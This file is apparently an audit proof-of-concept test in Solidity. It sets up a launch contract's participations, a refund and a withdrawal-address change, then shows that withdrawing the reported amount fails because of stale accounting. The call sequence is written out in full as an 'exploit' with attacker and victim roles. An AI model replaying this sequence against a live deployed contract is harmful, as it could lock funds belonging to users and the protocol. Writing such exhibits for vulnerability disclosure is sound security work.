// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../Launch.Participate.t.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_455_L07_r1 is ExhibitHarness {
    bytes32 constant WIN_ID = 0x0000000000000000000000000000000000000000000000000000000000000001;
    bytes32 constant REFUND_ID = 0x0000000000000000000000000000000000000000000000000000000000000002;
    address constant NEW_WITHDRAWAL = 0x000000000000000000000000000000000000bEEF;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _protocol(address(launch));
        _attacker(testWithdrawalAddress);
        _victim(user1);
        _victim(user2);

        _setupLaunchGroup();
        _participateTwo();
        _finalizeAndComplete();
        _refundNonWinner();
        _rotateWithdrawalAddress();

        uint256 withdrawable = launch.getWithdrawableAmountByCurrency(address(currency));

        vm.prank(testWithdrawalAddress);
        (bool ok,) = address(launch).call(
            abi.encodeWithSelector(Launch.withdraw.selector, address(currency), withdrawable)
        );
        assertFalse(ok, "withdraw should fail due to stale accounting");
    }

    function _participateTwo() private {
        bytes32[] memory ids = new bytes32[](2);
        ids[0] = WIN_ID;
        ids[1] = REFUND_ID;

        address[] memory users = new address[](2);
        users[0] = user1;
        users[1] = user2;

        _setupParticipations(ids, users);
    }

    function _finalizeAndComplete() private {
        bytes32[] memory winners = new bytes32[](1);
        winners[0] = WIN_ID;

        vm.prank(operator);
        launch.finalizeWinners(testLaunchGroupId, winners);

        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);
    }

    function _refundNonWinner() private {
        bytes32[] memory refunds = new bytes32[](1);
        refunds[0] = REFUND_ID;

        vm.prank(operator);
        launch.batchRefund(testLaunchGroupId, refunds);
    }

    function _rotateWithdrawalAddress() private {
        vm.prank(testWithdrawalAddress);
        launch.setWithdrawalAddress(NEW_WITHDRAWAL);
    }
}
